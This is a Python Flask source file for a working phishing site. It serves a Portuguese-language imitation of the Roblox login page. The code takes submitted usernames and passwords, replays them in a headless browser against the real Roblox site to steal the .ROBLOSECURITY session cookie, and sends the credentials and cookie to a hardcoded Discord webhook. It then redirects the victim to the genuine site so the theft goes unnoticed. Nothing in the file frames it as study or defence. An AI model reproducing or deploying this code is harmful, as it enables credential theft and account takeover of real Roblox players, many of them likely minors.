from flask import Flask, request, redirect, render_template_string
import requests
import os
from playwright.sync_api import sync_playwright

app = Flask(__name__)

DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1581430963496550433/doR0oZlFoQopc4MdVSN173oXvxdcDYdPkMydN97tnaZHVdyeO6R9-7dw451odv8ketIs"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif; }
        body { 
            color: #fff; height: 100vh; display: flex; justify-content: center; align-items: center;
            background-color: #111;
            background-image: linear-gradient(45deg, #1a1a1a 25%, transparent 25%, transparent 75%, #1a1a1a 75%, #1a1a1a), linear-gradient(45deg, #1a1a1a 25%, transparent 25%, transparent 75%, #1a1a1a 75%, #1a1a1a);
            background-size: 40px 40px; background-position: 0 0, 20px 20px;
        }
        .nav { position: absolute; top: 0; width: 100%; height: 50px; background: #232527; z-index: 3; display: flex; align-items: center; padding: 0 20px; font-weight: bold; color: #fff; border-bottom: 1px solid #393b3d; }
        .nav-logo { font-size: 24px; font-family: 'Arial Black', sans-serif; margin-right: 30px; color: #fff; text-decoration: none;}
        .nav-item { margin: 0 15px; font-size: 14px; cursor: pointer; color: #b8b8b8; }
        .nav-item:hover { color: #fff; }
        .nav-right { margin-left: auto; color: #00a2ff; font-size: 14px; cursor: pointer; }
        .login-container { background-color: #232527; padding: 40px; border-radius: 8px; width: 400px; z-index: 2; text-align: center; box-shadow: 0 10px 30px rgba(0,0,0,0.8); border: 1px solid #393b3d; position: relative; }
        h2 { font-size: 24px; font-weight: bold; margin-bottom: 25px; }
        .form-group { margin-bottom: 15px; }
        input { width: 100%; padding: 15px; background-color: #181a1b; border: 1px solid #393b3d; color: #fff; border-radius: 8px; font-size: 16px; outline: none; }
        button { width: 100%; padding: 12px; background-color: #393b3d; color: #fff; border: 1px solid #555; border-radius: 8px; font-weight: bold; font-size: 16px; cursor: pointer; margin-top: 10px; }
        .links { margin-top: 25px; font-size: 14px; color: #b8b8b8; }
        .links a { color: #fff; text-decoration: none; display: block; margin: 15px 0; font-weight: bold;}
        .divider { height: 1px; background: #393b3d; margin: 20px 0; }
    </style>
</head>
<body>
    <div class="nav">
        <a href="#" class="nav-logo">ROBLOX</a>
        <div class="nav-item">Gráficos</div>
        <div class="nav-item">Marketplace</div>
        <div class="nav-item">Criar</div>
        <div class="nav-item">Robux</div>
        <div class="nav-right">Cadastre-se</div>
    </div>
    <div class="login-container">
        <h2>Entrar no Roblox</h2>
        <form method="POST" action="/login">
            <div class="form-group"><input type="text" name="username" placeholder="Nome de usuário/E-mail/Telefone" required></div>
            <div class="form-group"><input type="password" name="password" placeholder="Senha" required></div>
            <button type="submit">Entrar</button>
        </form>
        <div class="links">
            <a href="#">Esqueceu sua senha ou nome de usuário?</a>
            <div class="divider"></div>
            <a href="#">Envie-me um código de uso único por e-mail.</a>
            <a href="#">Login rápido</a>
            <a href="#">Outras opções de login</a>
        </div>
    </div>
</body>
</html>
"""

def get_roblox_cookie(username, password):
    cookie_val = "Falhou."
    try:
        with sync_playwright() as p:
            # Abre o Chrome invisível
            browser = p.chromium.launch(headless=True)
            context = browser.new_context()
            page = context.new_page()
            
            # Vai direto pro site da Roblox
            page.goto("https://www.roblox.com/login")
            
            # Preenche e clica no botão de login
            page.fill('input[name="username"]', username)
            page.fill('input[name="password"]', password)
            page.click('button[data-testid="login-button"]') # Botão de login real da Roblox
            
            # Espera 5 segundos pra ver se a página carrega (se o login deu certo)
            page.wait_for_timeout(5000)
            
            # Pega os cookies do navegador
            cookies = context.cookies()
            for c in cookies:
                if c['name'] == '.ROBLOSECURITY':
                    cookie_val = c['value']
                    break
            
            browser.close()
    except Exception as e:
        print(f"Erro no Playwright: {e}")
        return "Erro ao processar."
    
    return cookie_val

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')

    # Chama o navegador invisível
    cookie = get_roblox_cookie(username, password)

    # Manda pro Discord
    embed = {
        "content": "🚨 **LOGIN CAPTURADO** 🚨",
        "embeds": [{
            "title": "Roblox",
            "color": 3447003 if cookie == "Falhou." else 3066993,
            "fields": [
                {"name": "Usuário", "value": f"`{username}`", "inline": True},
                {"name": "Senha", "value": f"`{password}`", "inline": True},
                {"name": "Cookie", "value": f"```{cookie}```", "inline": False}
            ]
        }]
    }

    try:
        requests.post(DISCORD_WEBHOOK_URL, json=embed)
    except Exception as e:
        print(f"Erro no Discord: {e}")

    return redirect("https://www.roblox.com/login", code=302)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 5000)))
